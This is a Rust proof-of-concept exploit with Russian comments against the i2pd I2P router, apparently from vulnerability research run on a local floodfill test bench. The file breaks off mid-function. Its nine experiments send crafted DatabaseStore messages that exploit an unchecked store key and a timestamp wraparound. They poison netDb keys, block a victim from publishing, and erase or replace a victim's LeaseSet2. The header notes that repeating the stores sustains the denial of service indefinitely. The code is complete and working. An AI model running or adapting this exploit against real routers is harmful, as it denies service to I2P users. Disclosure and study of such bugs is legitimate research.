//! POC: i2pd не сверяет ключ `DatabaseStore` с identity `LeaseSet2`
//! (запись 49 в `notes/i2pd-bugs.md`).
//!
//! ## В чём ошибка рассуждения «чужой LS2 подписать нельзя»
//!
//! Подпись `LeaseSet2` действительно нельзя подделать: i2pd проверяет её
//! **identity из самого тела** (`LeaseSet2::VerifySignature (identity, …)`,
//! `LeaseSet.cpp:368-369`, `:383-395`), а клиент сверяет identity с ключом
//! и на вставке (`Destination.cpp:495`), и на обновлении (`:449-450`).
//! Но ключ netDb — это отдельное, ничем не связанное поле
//! `DatabaseStore`: `IdentHash ident (buf)` (`NetDb.cpp:421`) уходит в
//! `AddLeaseSet2 (ident, …)` (`:403-431`) и становится ключом
//! `m_LeaseSets[ident]`. `AddLeaseSet2` **не сравнивает**
//! `leaseSet->GetIdentHash ()` (`LeaseSet.h:237`) с `ident`. Значит
//! атакующему не нужно подписывать чужой LS2: он подписывает **свой**
//! (своим identity) и кладёт его под ключ жертвы.
//!
//! ## Что демонстрирует POC
//!
//! 1. LS2 `poison`, подписанный ключами A, кладётся под случайный ключ
//!    `K != A.ident`. i2pd пишет `LeaseSet2 updated: <K>`.
//! 2. `DatabaseLookup K` возвращает **байты poison** — чужой identity
//!    под чужим ключом. `DatabaseLookup A.ident` не находит ничего:
//!    запись индексируется только по store-ключу.
//! 3. LS2 `victim` (ключи B, `published = now`) кладётся под тот же `K`:
//!    у лежащего `poison` `published` больше (`now + 600`), поэтому
//!    `AddLeaseSet2` (`NetDb.cpp:409-411`) запись не заменяет — жертва
//!    не может опубликовать свой LS2 по этому ключу, пока не истечёт
//!    срок poison'а (у нас — `now + 660` с, т.е. ≤ 12 минут: «срок из
//!    будущего» i2pd не пропускает дальше `now + 720` с,
//!    `LeaseSet.cpp:460-467`).
//! 4. Контроль: тот же `victim` под своим `B.ident` сохраняется и
//!    отдаётся на lookup — путь store/lookup рабочий.
//! 5. **Выбивание настоящего LS2**: под `B.ident` шлётся LS2,
//!    подписанный чужим identity A, с `published = now + 600` и
//!    флагом `UNPUBLISHED_LEASESET`. `published` больше лежащего,
//!    `IsPublic ()` ложно → `m_LeaseSets.erase (B.ident)`
//!    (`NetDb.cpp:417-424`); lookup `B.ident` пуст. Обёртка из записи 48
//!    для этого не нужна.
//! 6. **Цепочка 49+51**: под `C.ident` жертвы кладётся её настоящий
//!    LS2 (тип 3), затем под тем же `C.ident` — `LeaseSet` (тип 1),
//!    подписанный ключами A. `AddLeaseSet` (`NetDb.cpp:363-398`) видит,
//!    что лежит не тип 1, уходит в `else` и **безусловно** заменяет
//!    LS2 на LS1 (`m_LeaseSets[ident] = leaseSet`, `:394`) — без
//!    сравнения published и без сверки identity с ключом. Lookup
//!    `C.ident` отдаёт LS1 от A.
//! 7. `wrapped`: свой LS2 с `published = 0xFFFF_FFFF` и `expires =
//!    0xFFFF`. Сумма заворачивается (запись 48), срок — 1970,
//!    `IsExpired ()` истинно; но `published` больше лежащего, поэтому
//!    `AddLeaseSet2` идёт в ветку `else` и **стирает** чужую запись
//!    (`m_LeaseSets.erase (ident)`, `NetDb.cpp:417-424`). После этого
//!    lookup `K` пуст. Это тот же эффект, но без `UNPUBLISHED` и
//!    независимо от `published` жертвы (заворот даёт максимум `u32`).
//! 8. **Тип 5 (`EncryptedLeaseSet2`) вытесняет чужой LS2** (тот же
//!    эффект через другую ветку `AddLeaseSet2`): под `D.ident` жертвы
//!    лежит её настоящий LS2 (тип 3), затем туда же кладётся валидный
//!    внешний слой типа 5, подписанный blinded-ключом A, с
//!    `published = now - 600`. Условие
//!    `it->second->GetStoreType () != storeType` (`NetDb.cpp:410`)
//!    срабатывает **без сравнения `published`**, объект типа 5
//!    `IsPublic ()` по внешнему слою всегда, поэтому `m_LeaseSets[ident]
//!    = leaseSet` (`:418`). Lookup `D.ident` отдаёт тип 5, а не LS2.
//! 9. **Тип 5 стирает запись заворотом** (запись 48): `published =
//!    0xFFFF_FFFF`, `expires = 0xFFFF` во внешнем слое дают срок 1970
//!    (`LeaseSet.cpp:514`); `ReadFromBufferEncrypted` не проверяет ни
//!    «срок из будущего», ни «published слишком старый», поэтому
//!    `AddLeaseSet2` уходит в `else` и стирает запись под `F.ident`.
//!
//! Итог: без единой подписи чужим ключом можно (а) занять ключ
//! destination'а своим LS2 и блокировать публикацию настоящего до ~12
//! минут, (б) стереть уже лежащий LS2, (в) заменить его на LS1 или на
//! внешний слой типа 5. Всё — одним `DatabaseStore` на флудфилл, ключ
//! destination'а публичен.
//! Клиенты i2pd такой объект отвергают (`GetIdentHash () != key`),
//! поэтому это отказ в разрешении адреса (`DoS`), а не `MITM`; но
//! netDb-кэш флудфилла отравляется именно потому, что store-ключ не
//! аутентифицирован. Повторяя store, атаку можно держать бесконечно:
//! у жертвы не остаётся записи, которую можно разрешить.
//!
//! ## Требования к стенду
//!
//! Стенд обязан быть флудфиллом (`NetDb.cpp:879-884`), а `DatabaseStore`
//! должен прийти напрямую, не из туннеля: LS-store с
//! `msg->from != nullptr` i2pd молча пропускает (`NetDb.cpp:885`), прямой
//! I2NP по SSU2 приходит с `from == nullptr`. Запуск:
//!
//! ```sh
//! UU_I2P_FLOODFILL=1 ./run-ssu2.sh 2>&1 | tee /tmp/opencode/i2pd-ssu2.log
//! UU_I2P_LIVE_RI=~/.local/opt/i2pd-uu/datadir/router.info \
//! UU_I2P_LIVE_SSU2=127.0.0.1:12345 \
//!     cargo run --example uu-i2p-poc-i2pd-netdb-key-mismatch
//! ```
//!
//! ## Ожидаемое в логе стенда
//!
//! ```text
//! NetDb: Store request: LeaseSet2 of type 3 for <K>
//! NetDb: LeaseSet2 updated: <K>                                   <-- poison
//! NetDb: Requested LeaseSet <K> found                             <-- lookup poison
//! NetDb: Requested LeaseSet not found for <A.ident>               <-- у identity пусто
//! NetDb: LeaseSet2 updated: <B.ident>                             <-- контроль victim
//! NetDb: Unpublished or expired or future LeaseSet2 received: <B.ident>  <-- опыт 5
//! NetDb: LeaseSet added: <C.ident>                                <-- опыт 6: LS1 под чужим ключом
//! NetDb: Unpublished or expired or future LeaseSet2 received: <K>  <-- wrapped стирает
//! NetDb: Requested LeaseSet not found for <K>                     <-- после стирания
//! NetDb: Store request: LeaseSet2 of type 5 for <D.ident>         <-- опыт 8
//! NetDb: LeaseSet2 updated: <D.ident>                             <-- тип 5 вытеснил LS2
//! NetDb: LeaseSet2 updated: <F.ident>                             <-- опыт 9: LS2 жертвы
//! NetDb: Unpublished or expired or future LeaseSet2 received: <F.ident>  <-- тип 5 стёр
//! ```

use std::net::{IpAddr, Ipv4Addr, SocketAddr};
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use tokio::net::UdpSocket;
use tokio::time::{Instant, sleep, timeout};
use tracing::{info, warn};
use tracing_subscriber::{EnvFilter, fmt};

use uu_i2p::{
    EncryptedLeaseSet2, I2PError, I2PTag, IdentHash,
    config::{DEFAULT_NET_ID, DEFAULT_VERSION},
    crypto::I2PX25519Keys,
    database_lookup::DatabaseLookup,
    database_store::{DatabaseStore, StoreType},
    i2np::I2npMessageType,
    i2np_message::I2npMessage,
    lease::Lease,
    lease_set::LeaseSet as LeaseSet1,
    lease_set2::{
        LEASESET2_FLAG_UNPUBLISHED_LEASESET, LeaseSet2, NETDB_STORE_TYPE_ENCRYPTED_LEASESET2,
    },
    private_keys::I2PPrivateKeys,
    router_info::{FullRouterInfo, RouterInfo, RouterInfoCaps},
    router_info_address::I2PAddress,
    ssu2_pool::{Ssu2Event, Ssu2Local, Ssu2Pool},
};

/// Срок lease в теле LS2, секунды.
const LEASE_TTL_SECS: u64 = 600;

/// `published` poison'а: `now + 600` с.
///
/// Больше этого значения занять ключ нельзя: `expiration` влезает не
/// дальше `now + 720` с («Expiration time is from future»,
/// `LeaseSet.cpp:460-467`), а `expires` неотрицателен.
const POISON_AHEAD_SECS: u32 = 600;

/// `expires` poison'а: срок `published + 60` не должен упереться в
/// 12-минутный предел.
const POISON_EXPIRES: u16 = 60;

/// `published` завернувшегося LS2: сумма с любым `expires > 0`
/// переполняет `u32` (`LeaseSet.cpp:338`).
const WRAPPED_PUBLISHED: u32 = u32::MAX;

/// `expires` завернувшегося LS2: сумма `0xFFFF_FFFF + 0xFFFF` даёт
/// `65_534` (1970, `IsExpired () == true`).
const WRAPPED_EXPIRES: u16 = u16::MAX;

/// Blinded-тип подписи в сети — `RedDSA` (11); i2pd проверяет его тем же
/// `EDDSA25519Verifier`, что и `EdDSA` (`Signature.h:583`).
const ENCRYPTED_BLINDED_SIG_TYPE: u16 = 11;

/// Лог стенда: его хвост POC читает сам.
const DEFAULT_LOG: &str = "/tmp/opencode/i2pd-ssu2.log";

fn now_secs() -> u32 {
    let ms = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .expect("system clock before epoch")
        .as_millis();
    u32::try_from(ms / 1000).unwrap_or(u32::MAX)
}

fn now_ms() -> u64 {
    u64::try_from(
        SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .expect("system clock before epoch")
            .as_millis(),
    )
    .expect("milliseconds since epoch exceed u64")
}

fn init_tracing() {
    let _ = fmt()
        .with_env_filter(EnvFilter::from_default_env())
        .try_init();
}

struct Args {
    ri_path: String,
    addr_override: Option<SocketAddr>,
    log_path: String,
}

fn parse_args() -> Args {
    let ri_path = std::env::args()
        .nth(1)
        .or_else(|| std::env::var("UU_I2P_LIVE_RI").ok());
    let Some(ri_path) = ri_path else {
        eprintln!(
            "usage: uu-i2p-poc-i2pd-netdb-key-mismatch <router.info> [host:port]\n\
             \n\
             (или UU_I2P_LIVE_RI=/path/to/router.info, UU_I2P_LIVE_SSU2=host:port,\n\
              UU_I2P_LIVE_LOG=/path/to/log)"
        );
        std::process::exit(1);
    };
    let addr_override = std::env::args()
        .nth(2)
        .or_else(|| std::env::var("UU_I2P_LIVE_SSU2").ok())
        .map(|s| s.parse::<SocketAddr>().expect("host:port"));
    let log_path = std::env::var("UU_I2P_LIVE_LOG").unwrap_or_else(|_| DEFAULT_LOG.to_owned());
    Args {
        ri_path,
        addr_override,
        log_path,
    }
}

/// Ждёт `Established`, попутно логируя прочие события.
async fn wait_established(pool: &Ssu2Pool) -> IdentHash {
    let deadline = Instant::now() + Duration::from_secs(20);
    loop {
        let remaining = deadline.saturating_duration_since(Instant::now());
        match timeout(remaining, pool.next_event())
            .await
            .expect("timeout waiting for Established")
            .expect("pool event")
        {
            Ssu2Event::Established { ident, .. } => return ident,
            Ssu2Event::Disconnected { ident } => panic!("disconnected from {}", ident.to_base64()),
            other => info!(?other, "event (before Established)"),
        }
    }
}

/// Наш `RouterInfo` — обычный роутер с published SSU2v4-адресом на
/// loopback (см. `uu-i2p-poc-i2pd-lease-set2-timestamp-wrap.rs`).
///
/// # Errors
///
/// Ошибки генерации ключей, сборки/сериализации `RouterInfo`, разбора
/// его в [`Ssu2Local::new`].
fn build_local(
    port: u16,
    static_keys: I2PX25519Keys,
    intro_key: [u8; 32],
) -> uu_i2p::error::Result<(Ssu2Local, I2PPrivateKeys)> {
    let keys = I2PPrivateKeys::generate_default()?;
    let address = I2PAddress::ssu2_published(
        IpAddr::V4(Ipv4Addr::LOCALHOST),
        port,
        I2PTag::from_array(*static_keys.public_key()),
        I2PTag::from_array(intro_key),
    );
    let body = RouterInfo::builder()
        .timestamp(now_ms())
        .add_address(address)
        .caps(RouterInfoCaps::default())
        .version(DEFAULT_VERSION)
        .net_id(i32::from(DEFAULT_NET_ID))
        .build();
    let ri_bytes = FullRouterInfo::from_keys(&keys, body)?.to_buffer()?;
    let local = Ssu2Local::new(static_keys, intro_key, ri_bytes, DEFAULT_NET_ID, false)?;
    Ok((local, keys))
}

/// Подписанный `LeaseSet2` вместе с identity, которой он подписан.
struct BuiltLs {
    ident: IdentHash,
    bytes: Vec<u8>,
}

/// Собирает LS2 с заданными `published`/`expires`/`flags` и одним lease.
///
/// # Errors
///
/// Ошибки генерации LS2 и сериализации.
fn build_ls(
    keys: &I2PPrivateKeys,
    gateway: IdentHash,
    published: u32,
    expires: u16,
    flags: u16,
) -> uu_i2p::error::Result<BuiltLs> {
    let ls = LeaseSet2::builder()
        .published_timestamp(published)
        .expires(expires)
        .flags(flags)
        .add_lease(Lease::new(
            gateway,
            rand::random::<u32>() | 1,
            (u64::from(now_secs()) + LEASE_TTL_SECS) * 1000,
        ))
        .build(keys)?;
    Ok(BuiltLs {
        ident: *ls.ident_hash(),
        bytes: ls.to_buffer()?,
    })
}

/// Собирает внешний слой `EncryptedLeaseSet2` (store type 5).
///
/// Это ровно то, что видит флудфилл: blinded-тип и ключ,
/// `published`/`expires`/`flags`, ciphertext и подпись blinded-ключом.
/// `key == nullptr` в `NetDb::AddLeaseSet2` (`NetDb.cpp:405`), поэтому
/// i2pd не сверяет ключ с identity destination'а и проверяет подпись по
/// **ключу из буфера** (`LeaseSet.cpp:495-535`) — слой самодостаточен,
/// подписать его можно любым своим ключом.
///
/// # Errors
///
/// Ошибки подписи и длины публичного ключа.
fn build_encrypted(
    blinded: &I2PPrivateKeys,
    published: u32,
    expires: u16,
    ciphertext: &[u8],
) -> uu_i2p::error::Result<Vec<u8>> {
    let mut out = Vec::new();
    out.extend_from_slice(&ENCRYPTED_BLINDED_SIG_TYPE.to_be_bytes());
    out.extend_from_slice(&blinded.public().signing_public_key()?);
    out.extend_from_slice(&published.to_be_bytes());
    out.extend_from_slice(&expires.to_be_bytes());
    out.extend_from_slice(&0u16.to_be_bytes()); // flags
    let len = u16::try_from(ciphertext.len()).expect("ciphertext < 64K");
    out.extend_from_slice(&len.to_be_bytes());
    out.extend_from_slice(ciphertext);
    // Подпись покрывает байт store type перед телом (`LeaseSet.cpp:383-395`).
    let mut signed = vec![NETDB_STORE_TYPE_ENCRYPTED_LEASESET2];
    signed.extend_from_slice(&out);
    out.extend_from_slice(&blinded.sign(&signed)?);
    Ok(out)
}

/// Хвост лога, начиная с `offset`: только строки про LS2 и store.
fn log_tail(path: &str, offset: u64) -> Vec<String> {
    let Ok(data) = std::fs::read(path) else {
        return Vec::new();
    };
    let start = usize::try_from(offset)
        .ok()
        .filter(|start| *start <= data.len())
        .unwrap_or(0);
    String::from_utf8_lossy(&data[start..])
        .lines()
        .filter(|line| {
            line.contains("LeaseSet")
                || line.contains("Store request")
                || line.contains("Not Floodfill")
                || line.contains("runtime error")
        })
        .map(str::to_owned)
        .collect()
}

fn log_len(path: &str) -> u64 {
    std::fs::metadata(path).map_or(0, |m| m.len())
}

/// Что i2pd ответил на `DatabaseLookup`.
#[derive(Debug)]
enum LookupReply {
    /// `DatabaseStore` — объект сохранён и отдан (тип, payload).
    Stored(StoreType, Vec<u8>),
    /// `DatabaseSearchReply` — объекта нет (число присланных хешей).
    NotFound(usize),
    /// Ответа не дождались.
    Timeout,
}

/// Посылает `DatabaseLookup` и ждёт ответ по тому же ключу.
///
/// # Errors
///
/// Ошибки отправки сообщения в пул.
async fn lookup(
    pool: &Ssu2Pool,
    peer: &IdentHash,
    key: IdentHash,
    our_ident: IdentHash,
) -> uu_i2p::error::Result<LookupReply> {
    let lookup = DatabaseLookup::new_lease_set(key, our_ident, None, vec![]);
    let message = I2npMessage::new(I2npMessageType::DatabaseLookup, lookup.to_buffer()?);
    pool.send_to(peer, message).await?;

    let deadline = Instant::now() + Duration::from_secs(10);
    loop {
        let remaining = deadline.saturating_duration_since(Instant::now());
        if remaining.is_zero() {
            return Ok(LookupReply::Timeout);
        }
        let Ok(Ok(event)) = timeout(remaining, pool.next_event()).await else {
            return Ok(LookupReply::Timeout);
        };
        let Ssu2Event::Message { message, .. } = event else {
            continue;
        };
        match message.message_type() {
            I2npMessageType::DatabaseStore => {
                let store = DatabaseStore::from_buffer(message.payload())?;
                if store.key == key {
                    return Ok(LookupReply::Stored(
                        store.store_type,
                        store.payload_raw().to_vec(),
                    ));
                }
            }
            I2npMessageType::DatabaseSearchReply => {
                let reply = uu_i2p::DatabaseSearchReply::from_buffer(message.payload())?;
                if reply.key == key {
                    return Ok(LookupReply::NotFound(reply.peer_hashes.len()));
                }
            }
            _ => {}
        }
    }
}

/// Печатает результат lookup и сверяет payload с ожидаемым.
fn report(label: &str, reply: &LookupReply, expected: Option<&[u8]>, note: &str) {
    match reply {
        LookupReply::Stored(store_type, bytes) => {
            let verdict = match expected {
                Some(expected) if expected == bytes.as_slice() => "payload совпал с ожидаемым",
                Some(_) => "payload ДРУГОЙ",
                None => "неожиданно найден",
            };
            println!(
                "  {label}: DatabaseStore {:?}, {} байт — {verdict} ({note})",
                store_type,
                bytes.len()
            );
        }
        LookupReply::NotFound(hashes) => {
            println!("  {label}: не найден, search reply с {hashes} хешами ({note})");
        }
        LookupReply::Timeout => println!("  {label}: ответа нет ({note})"),
    }
}

/// Шлёт `DatabaseStore` с заданным store-ключом и печатает хвост лога.
async fn store_raw(
    pool: &Ssu2Pool,
    peer: &IdentHash,
    key: IdentHash,
    store_type: StoreType,
    bytes: &[u8],
    log_path: &str,
    label: &str,
) {
    let offset = log_len(log_path);
    let store = DatabaseStore::new_lease_set_typed(key, store_type, bytes.to_vec())
        .expect("lease-set store type");
    pool.send_to(
        peer,
        I2npMessage::new(
            I2npMessageType::DatabaseStore,
            store.to_buffer().expect("store"),
        ),
    )
    .await
    .expect("send store");
    println!(
        "  store «{label}»: ключ {}, тип {store_type:?}, {} байт",
        key.to_base32(),
        bytes.len()
    );
    sleep(Duration::from_secs(2)).await;

    let lines = log_tail(log_path, offset);
    if lines.is_empty() {
        warn!(
            "в логе {log_path} нет новых строк — стенд не флудфилл (UU_I2P_FLOODFILL=1) \
             или лог пишется в другой файл (UU_I2P_LIVE_LOG)"
        );
    } else {
        for line in &lines {
            println!("    log: {line}");
        }
    }
}

/// Шлёт `DatabaseStore` с `LeaseSet2` (тип 3) под заданным store-ключом.
async fn store(
    pool: &Ssu2Pool,
    peer: &IdentHash,
    key: IdentHash,
    ls: &BuiltLs,
    log_path: &str,
    label: &str,
) {
    println!("  identity LS2: {}", ls.ident.to_base32());
    store_raw(
        pool,
        peer,
        key,
        StoreType::LeaseSet2,
        &ls.bytes,
        log_path,
        label,
    )
    .await;
}

/// Подключение к стенду: возвращает пул, идентификатор i2pd и наш ident.
async fn prepare(args: &Args) -> (Ssu2Pool, IdentHash, IdentHash) {
    let ri_bytes = std::fs::read(&args.ri_path).expect("read RouterInfo");
    let remote_ri = FullRouterInfo::from_buffer(&ri_bytes).expect("parse RouterInfo");
    let i2pd = *remote_ri.ident_hash();

    let socket = UdpSocket::bind("127.0.0.1:0").await.expect("bind udp");
    let local_addr = socket.local_addr().expect("local_addr");
    let static_keys = I2PX25519Keys::generate();
    let intro: [u8; 32] = rand::random();
    let (local, our_keys) =
        build_local(local_addr.port(), static_keys, intro).expect("build our RouterInfo");
    let ours = *our_keys.public().ident_hash();
    let pool = Ssu2Pool::with_socket(socket, local).expect("Ssu2Pool");

    println!();
    println!("RouterInfo i2pd: {}", args.ri_path);
    println!("Лог i2pd:        {}", args.log_path);
    println!("Наш роутер:      {}", ours.to_base64());

    let ident = timeout(Duration::from_secs(20), async {
        match args.addr_override {
            Some(addr) => pool.connect_to(&ri_bytes, addr).await,
            None => pool.connect(&ri_bytes).await,
        }
    })
    .await
    .expect("connect timeout")
    .expect("connect failed");
    assert_eq!(ident, i2pd, "connected to a different router");
    let _ = wait_established(&pool).await;
    println!("SSU2: соединение с i2pd установлено");
    (pool, i2pd, ours)
}

/// Все опыты: занятие чужого ключа, блокировка, контроль, стирание.
async fn experiments(args: &Args, pool: &Ssu2Pool, i2pd: IdentHash, ours: IdentHash) {
    let keys_a = I2PPrivateKeys::generate_default().expect("keys A");
    let keys_b = I2PPrivateKeys::generate_default().expect("keys B");
    let keys_c = I2PPrivateKeys::generate_default().expect("keys C");
    let poison = build_ls(
        &keys_a,
        ours,
        now_secs().saturating_add(POISON_AHEAD_SECS),
        POISON_EXPIRES,
        0,
    )
    .expect("poison LS2");
    let victim = build_ls(&keys_b, ours, now_secs(), 600, 0).expect("victim LS2");
    let unpublished = build_ls(
        &keys_a,
        ours,
        now_secs().saturating_add(POISON_AHEAD_SECS),
        POISON_EXPIRES,
        LEASESET2_FLAG_UNPUBLISHED_LEASESET,
    )
    .expect("unpublished LS2");
    let wrapped =
        build_ls(&keys_a, ours, WRAPPED_PUBLISHED, WRAPPED_EXPIRES, 0).expect("wrapped LS2");
    let victim2 = build_ls(&keys_c, ours, now_secs(), 600, 0).expect("victim2 LS2");
    let ls1 = LeaseSet1::from_keys(
        &keys_a,
        vec![Lease::new(
            ours,
            rand::random::<u32>() | 1,
            (u64::from(now_secs()) + LEASE_TTL_SECS) * 1000,
        )],
    )
    .expect("LS1")
    .to_buffer()
    .expect("LS1 bytes");
    assert_ne!(
        victim2.ident,
        *keys_a.public().ident_hash(),
        "LS1 совпал с identity victim2"
    );

    // Ключ жертвы: любой `IdentHash`, к identity poison'а отношения не имеет.
    let key: IdentHash = IdentHash::from_array(rand::random());
    assert_ne!(key, poison.ident, "случайный ключ совпал с identity poison");
    assert_ne!(key, victim.ident, "случайный ключ совпал с identity victim");
    assert_ne!(key, ours, "случайный ключ совпал с нашим ident");

    println!();
    println!("--- Опыт 1: poison под ЧУЖИМ ключом ---");
    println!("  ключ store K:     {}", key.to_base32());
    println!("  identity poison:  {}", poison.ident.to_base32());
    store(pool, &i2pd, key, &poison, &args.log_path, "poison").await;
    report(
        "lookup K",
        &lookup(pool, &i2pd, key, ours).await.expect("lookup K"),
        Some(&poison.bytes),
        "i2pd отдаёт LS2, подписанный не тем identity",
    );

    println!();
    println!("--- Опыт 2: lookup по настоящему identity poison'а ---");
    report(
        "lookup A.ident",
        &lookup(pool, &i2pd, poison.ident, ours)
            .await
            .expect("lookup A"),
        None,
        "запись индексируется только по store-ключу",
    );

    println!();
    println!("--- Опыт 3: victim под тем же K (published меньше) ---");
    store(pool, &i2pd, key, &victim, &args.log_path, "victim").await;
    report(
        "lookup K",
        &lookup(pool, &i2pd, key, ours).await.expect("lookup K"),
        Some(&poison.bytes),
        "poison не заменён: настоящий LS2 не публикуется",
    );

    println!();
    println!("--- Опыт 4: контроль — victim под своим identity ---");
    store(
        pool,
        &i2pd,
        victim.ident,
        &victim,
        &args.log_path,
        "victim (свой ключ)",
    )
    .await;
    report(
        "lookup B.ident",
        &lookup(pool, &i2pd, victim.ident, ours)
            .await
            .expect("lookup B"),
        Some(&victim.bytes),
        "store/lookup рабочий",
    );

    erase_real_ls2(args, pool, i2pd, ours, &victim, &unpublished).await;
    chain_lease_set1_overwrites_ls2(args, pool, i2pd, ours, &victim2, &ls1).await;
    erase_by_wrapped_published(args, pool, i2pd, ours, key, &wrapped).await;
    chain_encrypted_overwrites_ls2(args, pool, i2pd, ours).await;
    erase_by_encrypted_wrapped(args, pool, i2pd, ours).await;
}

/// Опыт 5: стирает настоящий LS2 жертвы из-под её же ключа.
///
/// Объект подписан чужим identity A, но флаг `UNPUBLISHED_LEASESET` и
/// `published = now + 600` проходят проверки `AddLeaseSet2`, после чего
/// запись жертвы удаляется (`NetDb.cpp:417-424`).
async fn erase_real_ls2(
    args: &Args,
    pool: &Ssu2Pool,
    i2pd: IdentHash,
    ours: IdentHash,
    victim: &BuiltLs,
    unpublished: &BuiltLs,
) {
    println!();
    println!("--- Опыт 5: выбивание настоящего LS2 под его собственным B.ident ---");
    store(
        pool,
        &i2pd,
        victim.ident,
        unpublished,
        &args.log_path,
        "unpublished (подпись чужого identity A)",
    )
    .await;
    report(
        "lookup B.ident",
        &lookup(pool, &i2pd, victim.ident, ours)
            .await
            .expect("lookup B"),
        None,
        "LS2 жертвы стёрт из флудфилла без её подписи",
    );
}

/// Опыт 6: цепочка 49+51 — LS1 вытесняет чужой LS2 под его ключом.
///
/// Настоящий LS2 жертвы кладётся под `C.ident`, затем туда же — LS1,
/// подписанный A. `AddLeaseSet` заменяет LS2 безусловно.
async fn chain_lease_set1_overwrites_ls2(
    args: &Args,
    pool: &Ssu2Pool,
    i2pd: IdentHash,
    ours: IdentHash,
    victim2: &BuiltLs,
    ls1: &[u8],
) {
    println!();
    println!("--- Опыт 6: цепочка 49+51 — LS1 затирает чужой LS2 под его ключом ---");
    store(
        pool,
        &i2pd,
        victim2.ident,
        victim2,
        &args.log_path,
        "victim2 (свой LS2)",
    )
    .await;
    report(
        "lookup C.ident",
        &lookup(pool, &i2pd, victim2.ident, ours)
            .await
            .expect("lookup C"),
        Some(&victim2.bytes),
        "лежит настоящий LS2 жертвы",
    );
    store_raw(
        pool,
        &i2pd,
        victim2.ident,
        StoreType::LeaseSet,
        ls1,
        &args.log_path,
        "LS1, подписанный А, под C.ident",
    )
    .await;
    report(
        "lookup C.ident",
        &lookup(pool, &i2pd, victim2.ident, ours)
            .await
            .expect("lookup C"),
        Some(ls1),
        "LS2 заменён на LS1 без сверки identity и published",
    );
}

/// Опыт 7: стирает запись под `K` завернувшимся `published`.
///
/// `published = 0xFFFF_FFFF` больше любого хранимого значения, а
/// `expires = 0xFFFF` заворачивает срок в 1970 (запись 48), поэтому
/// `AddLeaseSet2` уходит в `else` и удаляет запись.
async fn erase_by_wrapped_published(
    args: &Args,
    pool: &Ssu2Pool,
    i2pd: IdentHash,
    ours: IdentHash,
    key: IdentHash,
    wrapped: &BuiltLs,
) {
    println!();
    println!("--- Опыт 7: завернувшийся LS2 с published = 0xFFFF_FFFF стирает K ---");
    store(
        pool,
        &i2pd,
        key,
        wrapped,
        &args.log_path,
        "wrapped (срок 1970)",
    )
    .await;
    report(
        "lookup K",
        &lookup(pool, &i2pd, key, ours).await.expect("lookup K"),
        None,
        "чужая запись стёрта без подписи её ключом",
    );
}

/// Опыт 8: тип 5 (`EncryptedLeaseSet2`) вытесняет настоящий LS2 под его
/// ключом, хотя `published` у типа 5 **меньше**.
///
/// `AddLeaseSet2` входит в ветку из-за смены store type
/// (`NetDb.cpp:410-411`), `published` не сравнивается; внешний слой
/// `IsPublic () == true` (флаги этого слоя не читаются), поэтому
/// `m_LeaseSets[ident] = leaseSet` (`:418`). Lookup отдаёт тип 5.
async fn chain_encrypted_overwrites_ls2(
    args: &Args,
    pool: &Ssu2Pool,
    i2pd: IdentHash,
    ours: IdentHash,
) {
    let victim_keys = I2PPrivateKeys::generate_default().expect("keys victim3");
    let victim3 = build_ls(&victim_keys, ours, now_secs(), 600, 0).expect("victim3 LS2");
    let attacker_keys = I2PPrivateKeys::generate_default().expect("keys attacker");
    // `published` заведомо старше настоящего LS2 (`now`), но expiration
    // (published + 3600) ещё в будущем — флудфилл такой слой принимает.
    let encrypted = build_encrypted(
        &attacker_keys,
        now_secs().saturating_sub(600),
        3600,
        &[0x5A; 32],
    )
    .expect("EncryptedLeaseSet2");
    // Наш разбор должен принять те же байты, иначе POC проверял бы не то.
    let parsed = EncryptedLeaseSet2::from_buffer(&encrypted, u64::from(now_secs()))
        .expect("наш разбор EncryptedLeaseSet2");
    parsed.verify(&encrypted).expect("внешняя подпись типа 5");
    assert_eq!(parsed.buffer_len(), encrypted.len());

    println!();
    println!("--- Опыт 8: тип 5 вытесняет настоящий LS2 под его ключом ---");
    store(
        pool,
        &i2pd,
        victim3.ident,
        &victim3,
        &args.log_path,
        "victim3 (свой LS2)",
    )
    .await;
    report(
        "lookup D.ident",
        &lookup(pool, &i2pd, victim3.ident, ours)
            .await
            .expect("lookup D"),
        Some(&victim3.bytes),
        "лежит настоящий LS2 жертвы",
    );
    store_raw(
        pool,
        &i2pd,
        victim3.ident,
        StoreType::EncryptedLeaseSet2,
        &encrypted,
        &args.log_path,
        "EncryptedLeaseSet2, подписанный A, под D.ident",
    )
    .await;
    report(
        "lookup D.ident",
        &lookup(pool, &i2pd, victim3.ident, ours)
            .await
            .expect("lookup D"),
        Some(&encrypted),
        "LS2 заменён типом 5: published не сравнивался",
    );
}

/// Опыт 9: тип 5 стирает запись под `F.ident` заворотом срока.
///
/// Во внешнем слое `published = 0xFFFF_FFFF`, `expires = 0xFFFF`;
/// `ReadFromBufferEncrypted` не проверяет ни «срок из будущего», ни
/// «published слишком старый», а сумма заворачивается в 1970
/// (`LeaseSet.cpp:514`, запись 48). `IsExpired ()` истинно, поэтому
/// `AddLeaseSet2` уходит в `else` и стирает запись (`NetDb.cpp:417-424`).
async fn erase_by_encrypted_wrapped(
    args: &Args,
    pool: &Ssu2Pool,
    i2pd: IdentHash,
    ours: IdentHash,
) {
    let victim_keys = I2PPrivateKeys::generate_default().expect("keys victim4");
    let victim4 = build_ls(&victim_keys, ours, now_secs(), 600, 0).expect("victim4 LS2");
    let attacker_keys = I2PPrivateKeys::generate_default().expect("keys attacker");
    let wrapped = build_encrypted(
        &attacker_keys,
        WRAPPED_PUBLISHED,
        WRAPPED_EXPIRES,
        &[0x5A; 32],
    )
    .expect("wrapped EncryptedLeaseSet2");
    // Наш разбор помечает заворот `NumericRange` (зеркало бага 48);
    // i2pd заворот не проверяет и просто стирает запись.
    assert!(
        matches!(
            EncryptedLeaseSet2::from_buffer(&wrapped, 0),
            Err(I2PError::NumericRange { .. })
        ),
        "заворот published + expires должен быть NumericRange"
    );

    println!();
    println!("--- Опыт 9: завернувшийся тип 5 стирает запись под F.ident ---");
    store(
        pool,
        &i2pd,
        victim4.ident,
        &victim4,
        &args.log_path,
        "victim4 (свой LS2)",
    )
    .await;
    report(
        "lookup F.ident",
        &lookup(pool, &i2pd, victim4.ident, ours)
            .await
            .expect("lookup F"),
        Some(&victim4.bytes),
        "лежит настоящий LS2 жертвы",
    );
    store_raw(
        pool,
        &i2pd,
        victim4.ident,
        StoreType::EncryptedLeaseSet2,
        &wrapped,
        &args.log_path,
        "wrapped EncryptedLeaseSet2 (срок 1970)",
    )
    .await;
    report(
        "lookup F.ident",
